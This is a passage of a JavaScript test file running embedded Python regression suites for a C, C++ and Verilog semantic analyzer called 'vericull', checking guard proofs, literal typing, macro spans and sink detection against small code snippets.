# R13-M17: 4097-bit destination width triggers SEMANTIC_E_BUDGET (never bypasses 4096-bit cap!)
m17_refused = False
try:
    SEM.analyze_semantic("module m; wire [4096:0] y = 1'b1; endmodule\\n", [], lang="verilog")
except SEM.SemanticError as exc:
    m17_refused = "SEMANTIC_E_BUDGET" in str(exc)
res["r13_m17_4097_bit_width_budget_refused"] = m17_refused

# R13-L1: Malformed base-2 digit 4'b2 raises SemanticError (NEVER raw ValueError!)
l1_refused = False
try:
    SEM.analyze_semantic("module m; wire [3:0] y = 4'b2; endmodule\\n", [], lang="verilog")
except SEM.SemanticError as exc:
    l1_refused = "SEMANTIC_E_VERILOG" in str(exc)
res["r13_l1_malformed_based_digit_semantic_error"] = l1_refused

print(json.dumps(res))
`));
  for (const [k, v] of Object.entries(out)) {
    assert.equal(v, true, `R13 regression failed: ${k}`);
  }
});

test("Phase 18 Review R14 regression suite (R14-M1..M24, R14-L1..L2)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

# M1: Two-sided clamp arm violating upper bound MUST NOT publish <= 10
res["r14_m1_clamp_both_arms"] = not cm("void note(int);\\nstatic int ok(int x){return x < 0 ? 99 : (x > 10 ? 10 : x);}\\nvoid f(int d){d=ok(d); note(d);}\\n", "d <= 10")["claim_results"][1]["matched"]
# M2: Clamp return narrowing conversion (signed char) MUST be refused
res["r14_m2_clamp_return_conv"] = not cm("void note(int);\\nstatic signed char ok(int x){return x < 200 ? 200 : x;}\\nvoid f(int d){d=ok(d); note(d);}\\n", "d >= 200")["claim_results"][1]["matched"]
# M3: Assigning a boolean predicate (d = ok(d)) MUST NOT assume the predicate
res["r14_m3_assign_predicate_refused"] = not cm("void note(int);\\nstatic int ok(int x){return x < -5;}\\nvoid f(int d){d=ok(d); note(d);}\\n", "d < -5")["claim_results"][1]["matched"]
# M4: C octal constants (010 == 8, NOT 10)
res["r14_m4_octal_exact"] = (
    (not cm("void note(int);\\nstatic int ok(int x){return x < 010 ? 010 : x;}\\nvoid f(int d){d=ok(d); note(d);}\\n", "d >= 10")["claim_results"][1]["matched"])
    and cm("void note(int);\\nstatic int ok(int x){return x < 010 ? 010 : x;}\\nvoid f(int d){d=ok(d); note(d);}\\n", "d >= 8")["claim_results"][1]["matched"]
)
# M5: Unsigned integer-step normalization MUST NOT emit d > -1
res["r14_m5_unsigned_no_neg_step"] = not cm("void note(unsigned);\\nstatic int ok(unsigned x){return x>=0 && x<10;}\\nvoid f(unsigned d){if(!ok(d))return; note(d);}\\n", "d > -1")["claim_results"][1]["matched"]
# M6: Floating-point relational negation MUST refuse (NaN admits non-total order)
res["r14_m6_float_neg_nan_refused"] = not cm("void note(double);\\nstatic int ok(double x){return x>=10;}\\nvoid f(double d){if(ok(d))return; note(d);}\\n", "d < 10")["claim_results"][1]["matched"]
# M7: Safe disjunction implication direction (x < 10 || x == 12 || x == 14 MUST NOT imply d < 10 || d == 12)
res["r14_m7_disj_direction"] = not cm("void note(int);\\nstatic int ok(int x){return x < 10 || x == 12 || x == 14;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d < 10 || d == 12")["claim_results"][1]["matched"]
# M8: Side-effecting call in single return (touch(&x), x < 10) MUST be refused
r8 = cm("void note(int);\\nint touch(int *p){*p=0;return 1;}\\nint ok(int x){return (touch(&x), x<10);}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d < 10")
res["r14_m8_comma_call_impure"] = (not r8["claim_results"][1]["matched"]) and (not r8["interprocedural"]["guard_proven"])
# M9: Indirect function pointer call shadowing global ok MUST be refused
res["r14_m9_indirect_fnptr_refused"] = not cm("void note(int);\\nint ok(int x){return x<10;}\\nint all(int x){return 1;}\\nvoid f(int d){int (*ok)(int)=all; if(!ok(d))return; note(d);}\\n", "d < 10")["claim_results"][1]["matched"]
# M10: Delegated call inner conversion (int -> unsigned char) MUST be refused
res["r14_m10_delegated_conv_refused"] = not cm("void note(int);\\nint inner(unsigned char x){return x<10;}\\nint ok(int x){return inner(x);}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d < 10")["claim_results"][1]["matched"]
# M11: Converted RHS argument (int lim -> unsigned char y) MUST be refused
res["r14_m11_rhs_arg_conv_refused"] = not cm("void note(int);\\nint ok(int x,unsigned char y){return x<y;}\\nvoid f(int d){int lim=-1; if(!ok(d,lim))return; note(d);}\\n", "d < lim")["claim_results"][1]["matched"]
# M12: Mutated RHS variable between guard and sink invalidates predicate
res["r14_m12_mutated_rhs_invalidated"] = not cm("void note(int);\\nint ok(int x,int y){return x<y;}\\nvoid f(int d){int lim=10; if(!ok(d,lim))return; lim=0; note(d);}\\n", "d < lim")["claim_results"][1]["matched"]
# M13: Free global identifier MUST NOT be captured by caller local
res["r14_m13_global_capture_refused"] = not cm("void note(int);\\nint lim=10;\\nint ok(int x){return x<lim;}\\nvoid f(int d){int lim=0; if(!ok(d))return; note(d);}\\n", "d < lim")["claim_results"][1]["matched"]
# M14: Parameter callback named memset MUST NOT prove zeroing
res["r14_m14_memset_param_callback_refused"] = not cm("struct P{int flags; int ops;};\\nvoid nothing(struct P *p,int c,unsigned long n){(void)p;(void)c;(void)n;}\\nvoid r(struct P *p, void (*memset)(struct P*,int,unsigned long)){memset(p,0,sizeof(*p));}\\nvoid f(struct P *b){r(b,nothing); b->ops=1;}\\n", "b->flags = 0;", sink="b->ops=1;")["claim_results"][1]["matched"]
# M15: Conversion at separate earlier call site ok(z) MUST NOT taint valid ok(d)
r15 = cm("void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){double z=1; (void)ok(z); if(!ok(d))return; note(d);}\\n", "d < 10")
res["r14_m15_per_callsite_conv"] = r15["claim_results"][1]["matched"] and r15["interprocedural"]["guard_proven"]
# M16: Distinct call sites ok(d, 100) and ok(d, 10) MUST NOT be deduplicated away
res["r14_m16_distinct_callsites_kept"] = cm("void note(int);\\nint ok(int x,int lim){return x<lim;}\\nvoid f(int d){if(!ok(d,100))return; if(!ok(d,10))return; note(d);}\\n", "d < 10")["claim_results"][1]["matched"]
# M17: Unevaluated sizeof(note(d)) MUST NOT be treated as an executed sink
r17 = cm("int note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; (void)sizeof(note(d));}\\n", "d < 10", sink="note(d)")
res["r14_m17_unevaluated_sizeof_sink_ignored"] = (not r17["claim_results"][1]["matched"]) and (len(r17["interprocedural"]["sinks_found"]) == 0)
# M18: Sanitized UTF-8 comment & __FILE__ preserve exact original UTF-8 byte offsets
res["r14_m18_sanitizer_byte_provenance"] = (
    SEM.analyze_semantic("/*\\u00e9*/int sample=7;\\n", [{"needle": "sample", "must_be_absent": 0}], lang="c")["claim_results"][0]["offset"] == 10
    and SEM.analyze_semantic("const char *p=__FILE__; int sample=7;\\n", [{"needle": "sample", "must_be_absent": 0}], lang="c")["claim_results"][0]["offset"] == 28
)
# M19: Multiline macro argument keeps exact spelling location
res["r14_m19_multiline_macro_arg_span"] = (
    SEM.analyze_semantic("#define ID(x) x\\nint k=ID(\\n  123);\\n", [{"needle": "123", "must_be_absent": 0}], lang="c")["claim_results"][0]["offset"] == 28
)
# M20: Reversed macro expansion requires whole-match provenance containment
res["r14_m20_whole_match_containment"] = not SEM.analyze_semantic(
    "#define SW(a,b) b+a\\nint x=SW(2,3);\\n",
    [{"needle": "3 +2", "must_be_absent": 0, "span_start": 31, "span_end": 32}],
    lang="c",
)["claim_results"][0]["matched"]
# M21: Multi-token macro body spans FULL invocation (not 1-byte prefix)
res["r14_m21_macro_body_full_invocation_span"] = (
    (not SEM.analyze_semantic("#define NUMBER (42+1)\\nint k=NUMBER;\\n", [{"needle": "42", "must_be_absent": 0, "span_start": 28, "span_end": 29}], lang="c")["claim_results"][0]["matched"])
    and SEM.analyze_semantic("#define NUMBER (42+1)\\nint k=NUMBER;\\n", [{"needle": "42", "must_be_absent": 0, "span_start": 28, "span_end": 34}], lang="c")["claim_results"][0]["matched"]
)
# M22: Nested begin..end declaration MUST NOT overwrite module-level wire width
v22 = "module m; wire [3:0] y; if (1) begin : b wire [7:0] y; end assign y = ~4'h0; endmodule"
res["r14_m22_nested_verilog_scope_isolated"] = (
    (not SEM.analyze_semantic(v22, [{"needle": "8'hff", "must_be_absent": 0}], lang="verilog")["claim_results"][0]["matched"])
    and SEM.analyze_semantic(v22, [{"needle": "4'hf", "must_be_absent": 0}], lang="verilog")["claim_results"][0]["matched"]
)
# M23: Indexed part-select [0+:4] refused as declaration grammar
res["r14_m23_indexed_partsel_decl_refused"] = not SEM.analyze_semantic(
    "module m; wire [0+:4] y=4'd2|4'd1; endmodule", [{"needle": "4'h3", "must_be_absent": 0}], lang="verilog"
)["claim_results"][0]["matched"]
# M24: Zero-width based literal 0'b1 raises SemanticError
m24_exc = False
try:
    SEM.analyze_semantic("module m; wire [3:0] y=0'b1 | 4'h2; endmodule", [{"needle": "4'h3", "must_be_absent": 0}], lang="verilog")
except SEM.SemanticError as exc:
    m24_exc = "SEMANTIC_E_VERILOG" in str(exc)
res["r14_m24_zero_width_literal_refused"] = m24_exc
# L1: Inherited ANSI port width (output [7:0] a, b)
res["r14_l1_ansi_port_width_inherited"] = SEM.analyze_semantic(
    "module m(output [7:0] a,b); assign b = ~4'h0; endmodule", [{"needle": "8'hff", "must_be_absent": 0}], lang="verilog"
)["claim_results"][0]["matched"]
# L2: Dynamic packed bit-select y[i] has static width 1
res["r14_l2_dynamic_packed_bitselect_1bit"] = SEM.analyze_semantic(
    "module m(input [2:0] i); wire [7:0] y; assign y[i] = ~4'h0; endmodule", [{"needle": "1'b1", "must_be_absent": 0}], lang="verilog"
)["claim_results"][0]["matched"]

print(json.dumps(res))
`));
  for (const [k, v] of Object.entries(out)) {
    assert.equal(v, true, `R14 regression failed: ${k}`);
  }
});

test("Phase 18 Review R15 regression suite (R15-M1..M17, R15-L1..L5 paired positive & negative controls)", () => {
  const out = JSON.parse(py(`
import json
from vericull import semantic as SEM

res = {}
BT = chr(96)
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

# M1: Failed Clang compilation (undeclared identifier) MUST NOT emit proof; valid compilation DOES
r1_bad = cm("void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){ int z = undeclared_var; if(!ok(d))return; note(d); }\\n", "d < 10")
r1_ok = cm("void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){ int z = 1; (void)z; if(!ok(d))return; note(d); }\\n", "d < 10")
res["r15_m1_compile_gate"] = (not r1_bad["interprocedural"]["guard_proven"]) and r1_ok["claim_results"][1]["matched"]

# M2: Per-sink claim quantification (every sink must satisfy the SAME claim)
s2_bad = "void note(int);\\nint lt10(int x){return x<10;}\\nint gt0(int x){return x>0;}\\nvoid f1(int d){if(!lt10(d))return; note(d);}\\nvoid f2(int d){if(!gt0(d))return; note(d);}\\n"
s2_ok = "void note(int);\\nint lt10(int x){return x<10;}\\nvoid f1(int d){if(!lt10(d))return; note(d);}\\nvoid f2(int d){if(!lt10(d))return; note(d);}\\n"
res["r15_m2_per_sink_quantifier"] = (not cm(s2_bad, "d < 10")["claim_results"][1]["matched"]) and cm(s2_ok, "d < 10")["claim_results"][1]["matched"]

# M3: C++ inline member & namespace sinks included in inventory
s3_bad = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\nnamespace ns { void g(int d){ note(d); } }\\nstruct S { void h(int d){ note(d); } };\\n"
s3_ok = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\nnamespace ns { void g(int d){ if(!ok(d))return; note(d); } }\\nstruct S { void h(int d){ if(!ok(d))return; note(d); } };\\n"
r3_bad = cm(s3_bad, "d < 10", lang="cpp")
r3_ok = cm(s3_ok, "d < 10", lang="cpp")
res["r15_m3_cpp_nested_sinks"] = (not r3_bad["interprocedural"]["guard_proven"]) and len(r3_bad["interprocedural"]["sinks_found"]) == 3 and r3_ok["claim_results"][1]["matched"]

# M4: Returning fn pointer named exit refused; real noreturn stdlib exit accepted
s4_bad = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d, void (*exit)(int)){ if(!ok(d)) exit(1); note(d); }\\n"
s4_ok = "#include <stdlib.h>\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){ if(!ok(d)) exit(1); note(d); }\\n"
res["r15_m4_ast_terminating_edge"] = (not cm(s4_bad, "d < 10")["claim_results"][1]["matched"]) and cm(s4_ok, "d < 10")["claim_results"][1]["matched"]

# M5: Compound actual arg lim+1 mutated before sink invalidated; unmutated passes
s5_bad = "void note(int);\\nint ok(int x, int y){return x<y;}\\nvoid f(int d){int lim=10; if(!ok(d, lim+1))return; lim=0; note(d);}\\n"
s5_ok = "void note(int);\\nint ok(int x, int y){return x<y;}\\nvoid f(int d){int lim=10; if(!ok(d, lim+1))return; note(d);}\\n"
res["r15_m5_compound_arg_mutation"] = (not cm(s5_bad, "d < lim+1")["claim_results"][1]["matched"]) and cm(s5_ok, "d < lim+1")["claim_results"][1]["matched"]

# M6: Sink expression mutating guarded var refused
s6 = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; note(d = 20);}\\n"
res["r15_m6_sink_expr_mutation"] = not cm(s6, "d < 10", sink="note(d = 20);")["claim_results"][1]["matched"]

# M7: Nonstandard C++ memset overload refused; standard <cstring> memset accepted
s7_bad = "struct P{int flags; int ops;};\\nvoid memset(struct P*, int, unsigned long);\\nvoid r(struct P *p){ memset(p, 0, sizeof(*p)); }\\nvoid f(struct P *b){ r(b); b->ops = 1; }\\n"
s7_ok = "#include <cstring>\\nstruct P{int flags; int ops;};\\nvoid r(struct P *p){ memset(p, 0, sizeof(*p)); }\\nvoid f(struct P *b){ r(b); b->ops = 1; }\\n"
res["r15_m7_std_memset_only"] = (not cm(s7_bad, "b->flags = 0;", lang="cpp", sink="b->ops = 1;")["claim_results"][1]["matched"]) and cm(s7_ok, "b->flags = 0;", lang="cpp", sink="b->ops = 1;")["claim_results"][1]["matched"]

# M8: Exact integer division above 2^53 (no binary64 rounding)
s8 = "void note(long long);\\nint ok(long long x){return x == 9007199254740995LL / 1;}\\nvoid f(long long d){if(!ok(d))return; note(d);}\\n"
res["r15_m8_exact_int_div"] = (not cm(s8, "d == 9007199254740996")["claim_results"][1]["matched"]) and cm(s8, "d == 9007199254740995")["claim_results"][1]["matched"]

# M9: Fixed-width unsigned constant arithmetic wrap (4294967295U + 2U == 1U)
s9 = "void note(unsigned);\\nint ok(unsigned x){return x == 4294967295U + 2U;}\\nvoid f(unsigned d){if(!ok(d))return; note(d);}\\n"
res["r15_m9_unsigned_const_wrap"] = (not cm(s9, "d == 4294967297")["claim_results"][1]["matched"]) and cm(s9, "d == 1U")["claim_results"][1]["matched"]

# M10: Signed d < 10 MUST NOT match unsigned d < 10U; invalid suffix 10UU rejected
s10 = "void note(int);\\nint ok(int x){return x < 10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
res["r15_m10_signedness_and_suffix"] = (not cm(s10, "d < 10U")["claim_results"][1]["matched"]) and (not cm(s10, "d < 10UU")["claim_results"][1]["matched"]) and cm(s10, "d < 10")["claim_results"][1]["matched"]

# M11: _Generic controlling expr unevaluated AND VLA sizeof(int[note(d)]) evaluated
s11_gen = "int note(int);\\nint ok(int x){return x<10;}\\nint f(int d){ if(!ok(d))return 0; return _Generic(note(d), int: 1, default: 2); }\\n"
s11_vla = "int note(int);\\nint ok(int x){return x<10;}\\nint f(int d){ if(!ok(d))return 0; return (int)sizeof(int[note(d)]); }\\n"
res["r15_m11_generic_and_vla_sizeof"] = (
    len(cm(s11_gen, "d < 10", sink="note(d)")["interprocedural"]["sinks_found"]) == 0
    and len(cm(s11_vla, "d < 10", sink="note(d)")["interprocedural"]["sinks_found"]) == 1
    and cm(s11_vla, "d < 10", sink="note(d)")["claim_results"][1]["matched"]
)

# M12: Quoted parenthesis inside function-like macro invocation
s12 = '#define FOO(x) (42)\\nint k=FOO(")");\\n'
inv_s = s12.encode().index(b'FOO(")")')
inv_e = inv_s + len(b'FOO(")")')
res["r15_m12_quoted_paren_macro_span"] = (
    (not SEM.analyze_semantic(s12, [{"needle": "42", "must_be_absent": 0, "span_start": inv_s, "span_end": inv_e - 2}], lang="c")["claim_results"][0]["matched"])
    and SEM.analyze_semantic(s12, [{"needle": "42", "must_be_absent": 0, "span_start": inv_s, "span_end": inv_e}], lang="c")["claim_results"][0]["matched"]
)

# M13: Non-C maskers (Python & JS) preserve exact original UTF-8 byte offsets after multibyte comments
py_s = "# \\u00e9\\nx = 1\\n"
js_s = "/* \\u00e9 */\\nvar x = 1;\\n"
res["r15_m13_non_c_utf8_offsets"] = (
    SEM.analyze_semantic(py_s, [{"needle": "x", "must_be_absent": 0}], lang="python")["claim_results"][0]["offset"] == py_s.encode().index(b"x")
    and SEM.analyze_semantic(js_s, [{"needle": "var x", "must_be_absent": 0}], lang="js")["claim_results"][0]["offset"] == js_s.encode().index(b"var x")
)

# M14: Unsized Verilog literal MUST NOT wildcard-match sized 127'h3 claim
res["r15_m14_verilog_unsized_no_wildcard"] = (
    (not SEM.analyze_semantic("module m; wire [7:0] y = 3; endmodule", [{"needle": "127'h3", "must_be_absent": 0}], lang="verilog")["claim_results"][0]["matched"])
    and SEM.analyze_semantic("module m; wire [7:0] y = 3; endmodule", [{"needle": "8'h3", "must_be_absent": 0}], lang="verilog")["claim_results"][0]["matched"]
)

# M15 & M16: Tab whitespace in Verilog directives AND nested object-like macro rescan (paired positive & negative controls)
v15_pos = BT + "define\\tFLAG 1\\n" + BT + "ifdef\\tFLAG\\nmodule m; wire [7:0] y = 8'h5a; endmodule\\n" + BT + "endif\\n"
v15_neg = BT + "ifdef\\tUNDEF_FLAG\\nmodule m; wire [7:0] y = 8'h5a; endmodule\\n" + BT + "endif\\n"
v16_pos = BT + "define A 8'h5a\\n" + BT + "define B " + BT + "A\\nmodule m; wire [7:0] y = " + BT + "B; endmodule\\n"
v16_neg = BT + "define A 8'h5b\\n" + BT + "define B " + BT + "A\\nmodule m; wire [7:0] y = " + BT + "B; endmodule\\n"
res["r15_m15_verilog_tab_paired"] = (
    SEM.analyze_semantic(v15_pos, [{"needle": "8'h5a", "must_be_absent": 0}], lang="verilog")["claim_results"][0]["matched_by"] == "literal_active"
    and not SEM.analyze_semantic(v15_neg, [{"needle": "8'h5a", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]
)
res["r15_m16_verilog_nested_macro_paired"] = (
    SEM.analyze_semantic(v16_pos, [{"needle": "8'h5a", "must_be_absent": 0}], lang="verilog")["claim_results"][0]["matched_by"] == "literal_active"
    and not SEM.analyze_semantic(v16_neg, [{"needle": "8'h5a", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]
)

# M17 & L3: Linear O(N) Verilog scope pass keeps declarations immediately following end AND stays linear on 2000 stmts
import time as _time
vL3 = "module m; if (1) begin : b wire [3:0] a; end wire [7:0] z; assign z = ~4'h0; endmodule"
vL3_neg = "module m; if (1) begin : b wire [3:0] z; assign z = ~4'h0; end endmodule"
v_big = "module m; " + ("wire [3:0] a; " * 2000) + "wire [7:0] z; assign z = ~4'h0; endmodule"
_t0 = _time.monotonic()
r_big = SEM.analyze_semantic(v_big, [{"needle": "8'hff", "must_be_absent": 0}], lang="verilog")
_dt = _time.monotonic() - _t0
res["r15_m17_l3_verilog_linear_decl_after_end"] = (
    SEM.analyze_semantic(vL3, [{"needle": "8'hff", "must_be_absent": 0}], lang="verilog")["claim_results"][0]["matched_by"] == "verilog_constant_eval"
    and not SEM.analyze_semantic(vL3_neg, [{"needle": "8'hff", "must_be_absent": 0}], lang="verilog")["all_claims_satisfied"]
    and r_big["claim_results"][0]["matched_by"] == "verilog_constant_eval"
    and _dt < 2.0
)

# L1: Header-free parameter named INT_MAX does not collide with preamble
res["r15_l1_header_gated_preamble"] = cm("void note(int);\\nint ok(int x, int INT_MAX){return x < INT_MAX;}\\nvoid f(int d, int lim){if(!ok(d, lim))return; note(d);}\\n", "d < lim")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"

# L2: C++ int-returning comparison helper (bool -> int cast) succeeds
res["r15_l2_cpp_bool_to_int"] = cm("void note(int);\\nint ok(int x){return x < 10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n", "d < 10", lang="cpp")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"

# L5: Caller-side octal constant 010 normalized to 8 AND rejects 10
s_l5 = "void note(int);\\nint eq(int x, int y){return x == y;}\\nvoid f(int d){if(!eq(d, 010))return; note(d);}\\n"
res["r15_l5_caller_octal_normalized"] = (
    cm(s_l5, "d == 8")["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and cm(s_l5, "d == 10")["claim_results"][1]["matched_by"] == "none"
    and cm(s_l5, "d == 10")["all_claims_satisfied"]
)

print(json.dumps(res))
`));
  const expectedR15Keys = [
    "r15_m1_compile_gate", "r15_m2_per_sink_quantifier", "r15_m3_cpp_nested_sinks",
    "r15_m4_ast_terminating_edge", "r15_m5_compound_arg_mutation", "r15_m6_sink_expr_mutation",
    "r15_m7_std_memset_only", "r15_m8_exact_int_div", "r15_m9_unsigned_const_wrap",
    "r15_m10_signedness_and_suffix", "r15_m11_generic_and_vla_sizeof", "r15_m12_quoted_paren_macro_span",
    "r15_m13_non_c_utf8_offsets", "r15_m14_verilog_unsized_no_wildcard", "r15_m15_verilog_tab_paired",
    "r15_m16_verilog_nested_macro_paired", "r15_m17_l3_verilog_linear_decl_after_end",
    "r15_l1_header_gated_preamble", "r15_l2_cpp_bool_to_int", "r15_l5_caller_octal_normalized",
  ];
  for (const k of expectedR15Keys) {
    assert.equal(out[k], true, `R15 regression failed: ${k}`);
  }
});

test("Phase 18 Review R16 regression suite (R16-M1..M11, R16-L1..L3 paired controls & separate assertions)", () => {
  const out = JSON.parse(py(`
import copy, json
from vericull import semantic as SEM
from vericull import exec_witness as EW

res = {}
BT = chr(96)
def cm(src, needle, lang="c", sink="note(d);"):
    return SEM.analyze_semantic(src, [{"needle": sink, "must_be_absent": 0}, {"needle": needle, "must_be_absent": 1}], lang=lang)

# M1: C++ CXXConversionDecl and function-try-block sinks included in sinks_found (paired negative & positive)
s1_conv_bad = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\nstruct C { int d; operator int(){ note(d); return 0; } };\\n"
s1_conv_ok  = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\nstruct C { int d; operator int(){ if(!ok(d))return 0; note(d); return 0; } };\\n"
r1c_bad = cm(s1_conv_bad, "d < 10", lang="cpp")
r1c_ok  = cm(s1_conv_ok, "d < 10", lang="cpp")
s1_try_bad = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\nvoid g(int d) try { note(d); } catch (...) { }\\n"
s1_try_ok  = "void note(int);\\nint ok(int x){return x<10;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\nvoid g(int d) try { if(!ok(d))return; note(d); } catch (...) { }\\n"
r1t_bad = cm(s1_try_bad, "d < 10", lang="cpp")
r1t_ok  = cm(s1_try_ok, "d < 10", lang="cpp")
res["r16_m1_cpp_conversion_and_try_sinks"] = (
    len(r1c_bad["interprocedural"]["sinks_found"]) == 2
    and r1c_bad["claim_results"][1]["matched_by"] == "none"
    and r1c_bad["all_claims_satisfied"] is True
    and len(r1c_ok["interprocedural"]["sinks_found"]) == 2
    and r1c_ok["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r1c_ok["all_claims_satisfied"] is False
    and len(r1t_bad["interprocedural"]["sinks_found"]) == 2
    and r1t_bad["claim_results"][1]["matched_by"] == "none"
    and r1t_bad["all_claims_satisfied"] is True
    and len(r1t_ok["interprocedural"]["sinks_found"]) == 2
    and r1t_ok["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r1t_ok["all_claims_satisfied"] is False
)

# M2: Virtual headers apply at active #include site during preprocessing (#if 0 excluded; #if INT_MAX > 0 active)
s2_inact = "#if 0\\n#include <limits.h>\\n#endif\\nvoid note(int);\\nint ok(int x){return x < INT_MAX;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n"
s2_act_un = "#include <limits.h>\\nvoid note(int);\\nint ok(int x){return x < INT_MAX;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n#if INT_MAX > 0\\nvoid g(int d){ note(d); }\\n#endif\\n"
s2_act_ok = "#include <limits.h>\\nvoid note(int);\\nint ok(int x){return x < INT_MAX;}\\nvoid f(int d){if(!ok(d))return; note(d);}\\n#if INT_MAX > 0\\nvoid g(int d){ if(!ok(d))return; note(d); }\\n#endif\\n"
r2_inact = cm(s2_inact, "d < INT_MAX")
r2_un = cm(s2_act_un, "d < INT_MAX")
r2_ok = cm(s2_act_ok, "d < INT_MAX")
res["r16_m2_virtual_headers_in_preproc"] = (
    r2_inact["claim_results"][1]["matched_by"] == "none"
    and r2_inact["all_claims_satisfied"] is True
    and len(r2_un["interprocedural"]["sinks_found"]) == 2
    and r2_un["claim_results"][1]["matched_by"] == "none"
    and r2_un["all_claims_satisfied"] is True
    and len(r2_ok["interprocedural"]["sinks_found"]) == 2
    and r2_ok["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r2_ok["all_claims_satisfied"] is False
)

# M3: Base-specific C99 integer literal typing (0xffffffff is unsigned int -> 0xffffffff + 2 == 1U, NOT 4294967297L)
s3_long = "void note(long);\\nint ok(long x){return x == 4294967297L;}\\nvoid f(long d){if(!ok(d))return; note(d);}\\n"
s3_uint = "void note(unsigned);\\nint ok(unsigned x){return x == 1U;}\\nvoid f(unsigned d){if(!ok(d))return; note(d);}\\n"
r3_bad = cm(s3_long, "d == 0xffffffff + 2")
r3_ok  = cm(s3_uint, "d == 0xffffffff + 2")
r3_l_ok = cm(s3_long, "d == 0xffffffffL + 2")
res["r16_m3_hex_unsuffixed_uint_wrap"] = (
    r3_bad["claim_results"][1]["matched_by"] == "none"
    and r3_bad["all_claims_satisfied"] is True
    and r3_ok["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r3_ok["all_claims_satisfied"] is False
    and r3_l_ok["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
)

# M4: Nested sink-argument call mutating global variable invalidates bound (paired negative & positive)
s4_bad = "extern int d;\\nvoid change(void);\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(void){if(!ok(d))return; note((change(), d));}\\n"
s4_ok  = "extern int d;\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(void){if(!ok(d))return; note(d);}\\n"
r4_bad = cm(s4_bad, "d < 10", sink="note((change(), d));")
r4_ok  = cm(s4_ok, "d < 10", sink="note(d);")
res["r16_m4_nested_sink_arg_call_mutation"] = (
    len(r4_bad["interprocedural"]["sinks_found"]) == 1
    and r4_bad["claim_results"][1]["matched_by"] == "none"
    and r4_bad["all_claims_satisfied"] is True
    and len(r4_ok["interprocedural"]["sinks_found"]) == 1
    and r4_ok["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r4_ok["all_claims_satisfied"] is False
)

# M5: Separate volatile reads refused; non-volatile snapshot accepted
s5_bad = "extern volatile int d;\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(void){if(!ok(d))return; note(d);}\\n"
s5_ok  = "extern volatile int d;\\nvoid note(int);\\nint ok(int x){return x<10;}\\nvoid f(void){int snap = d; if(!ok(snap))return; note(snap);}\\n"
r5_bad = cm(s5_bad, "d < 10", sink="note(d);")
r5_ok  = cm(s5_ok, "snap < 10", sink="note(snap);")
res["r16_m5_volatile_stability"] = (
    len(r5_bad["interprocedural"]["sinks_found"]) == 1
    and r5_bad["claim_results"][1]["matched_by"] == "none"
    and r5_bad["all_claims_satisfied"] is True
    and len(r5_ok["interprocedural"]["sinks_found"]) == 1
    and r5_ok["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r5_ok["all_claims_satisfied"] is False
)

# M6: Whole-object memset invalidates field overwritten by sink WITHOUT losing untouched sibling facts
s6 = "#include <string.h>\\nstruct P{int flags; int other;};\\nvoid r(struct P *p){ memset(p, 0, sizeof(*p)); }\\nvoid f(struct P *b){ r(b); b->flags = 5; }\\n"
r6_over = cm(s6, "b->flags = 0;", sink="b->flags = 5;")
r6_whole = cm(s6, "memset(b, 0, sizeof(*b));", sink="b->flags = 5;")
r6_sib  = cm(s6, "b->other = 0;", sink="b->flags = 5;")
res["r16_m6_memset_sink_field_invalidation"] = (
    len(r6_over["interprocedural"]["sinks_found"]) == 1
    and r6_over["claim_results"][1]["matched_by"] == "none"
    and r6_over["all_claims_satisfied"] is True
    and r6_whole["claim_results"][1]["matched_by"] == "none"
    and r6_sib["claim_results"][1]["matched_by"] == "interprocedural_inlined_helper_guard"
    and r6_sib["all_claims_satisfied"] is False
)

# M7: Internal-linkage or multi-prototype user-defined no-op memset poisoned across ENTIRE redecl chain
